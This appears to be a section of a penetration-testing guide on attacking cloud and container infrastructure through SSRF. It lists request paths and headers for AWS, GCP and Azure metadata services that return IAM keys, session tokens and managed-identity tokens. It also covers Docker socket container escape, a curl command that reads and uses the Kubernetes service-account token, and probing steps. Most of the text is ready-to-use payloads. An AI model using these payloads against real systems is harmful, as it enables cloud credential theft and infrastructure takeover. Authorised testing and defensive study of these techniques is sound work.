# Layer 3: Cloud Metadata & Container Infrastructure Guide

Target: Applications hosted on public cloud providers (AWS, GCP, Azure) or running inside containerized environments (Docker, Kubernetes).

## 1. Cloud Instance Metadata Services (IMDS)
- **AWS IMDSv1 & IMDSv2**:
  - IMDSv1 (Direct): `GET http://169.254.169.254/latest/meta-data/`
  - IAM Role Name: `GET http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  - Token/Key Extraction: `GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>` (extracts `AccessKeyId`, `SecretAccessKey`, `Token`).
  - IMDSv2 Bypass Probes: Check for missing `HttpTokens=required` enforcement or reverse proxy header reflection.
  - User-Data Scripts: `GET http://169.254.169.254/latest/user-data` (often contains hardcoded API keys, bootstrap passwords, or database connection strings).
- **Google Cloud Platform (GCP)**:
  - Metadata URL: `http://metadata.google.internal/computeMetadata/v1/`
  - Service Account Token: `GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` with header `Metadata-Flavor: Google`.
- **Microsoft Azure**:
  - Metadata URL: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` with header `Metadata: true`.
  - Managed Identity Token: `GET http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` with header `Metadata: true`.

## 2. Container & Orchestration Boundaries
- **Docker Socket Exposure**:
  - Unauthenticated TCP socket: `http://127.0.0.1:2375/version` or `http://127.0.0.1:2375/containers/json`.
  - Mounted `/var/run/docker.sock` allowing container escape via privileged container creation.
- **Kubernetes Pod Service Accounts**:
  - Mounted token path: `/var/run/secrets/kubernetes.io/serviceaccount/token`.
  - Namespace path: `/var/run/secrets/kubernetes.io/serviceaccount/namespace`.
  - Testing API server permissions: `curl -k -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" https://kubernetes.default.svc/api/v1/namespaces/default/pods`.

## 3. Discriminating Probes
- **Step 1: IMDS Reachability Check**: Send non-disruptive query `GET http://169.254.169.254/latest/meta-data/ami-id` via candidate SSRF endpoints.
- **Step 2: Header Enforcement Probe**: If AWS IMDSv2 is enforced, attempt `PUT http://169.254.169.254/latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds: 60`.
- **Step 3: Kubernetes API Probe**: Check for exposed internal DNS `kubernetes.default.svc` or default Kubelet port `10250` unauthenticated metrics/pods (`https://<node-ip>:10250/pods`).
